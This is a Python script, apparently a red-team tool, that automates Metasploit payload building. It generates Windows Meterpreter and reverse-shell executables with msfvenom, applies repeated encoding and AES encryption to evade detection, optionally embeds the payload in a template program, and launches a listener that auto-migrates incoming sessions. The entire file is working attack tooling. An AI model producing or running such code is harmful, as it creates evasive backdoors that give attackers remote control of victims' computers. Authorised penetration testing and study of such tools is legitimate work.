#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
════════════════════════════════════════════════════════════════
 Metasploit Payload Manager - Blue-Trace Red Team
════════════════════════════════════════════════════════════════
 © 2026 Blue-Trace / Asadullah Sayeedi
 github.com/Asadullah-SaYeedi  |  DO NOT REMOVE THIS HEADER
════════════════════════════════════════════════════════════════
"""
import os, sys, time, socket, subprocess, random, string

PAYLOADS = {
 '1':('windows/meterpreter/reverse_tcp','x86'),
 '2':('windows/x64/meterpreter/reverse_tcp','x64'),
 '3':('windows/x64/meterpreter_reverse_tcp','x64'),
 '4':('windows/x64/shell_reverse_tcp','x64'),
}

def my_ip():
    try:
        s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM); s.connect(("8.8.8.8",80))
        ip=s.getsockname()[0]; s.close(); return ip
    except: return "127.0.0.1"

def build(ptype, lhost, lport, enc=True, tpl=False):
    payload,arch = PAYLOADS[ptype]
    out=f"payload_{int(time.time())}.exe"
    cmd=f"msfvenom -p {payload} LHOST={lhost} LPORT={lport}"
    if enc: cmd+=" -e x86/shikata_ga_nai -i 10"
    if enc and arch=='x64': cmd+=" --encrypt aes256 --encrypt-key "+''.join(random.choices(string.ascii_letters,k=16))
    if tpl and os.path.exists("/tmp/template.exe"): cmd+=" -x /tmp/template.exe -k"
    cmd+=f" -f exe -o {out}"
    print(f"[*] {cmd}")
    r=subprocess.run(cmd,shell=True,capture_output=True,text=True)
    if os.path.exists(out):
        print(f"[+] Built: {out} ({os.path.getsize(out)//1024} KB)")
        return out
    print("[!] Failed:", r.stderr[:200]); return None

def handler(ptype, lhost, lport):
    payload,_=PAYLOADS[ptype]
    rc=f"""use exploit/multi/handler
set PAYLOAD {payload}
set LHOST {lhost}
set LPORT {lport}
set ExitOnSession false
set AutoRunScript post/windows/manage/migrate
exploit -j
"""
    open("/tmp/h.rc","w").write(rc)
    print(f"[*] Handler on {lhost}:{lport}")
    os.system("msfconsole -q -r /tmp/h.rc")

def main():
    print("═"*50+"\n  PAYLOAD MANAGER - Blue-Trace\n"+"═"*50)
    ip=my_ip(); print(f"[*] Your IP: {ip}")
    print("\n[1] x86   [2] x64   [3] x64 stageless   [4] x64 shell")
    pt=input("[?] Type: ").strip() or '2'
    if pt not in PAYLOADS: pt='2'
    port=input("[?] Port (443): ").strip() or "443"
    tpl=input("[?] Use template? (y/n): ").lower()=='y'
    out=build(pt, ip, port, True, tpl)
    if out and input("[?] Start handler? (y/n): ").lower()=='y':
        handler(pt, ip, port)

if __name__=='__main__':
    main()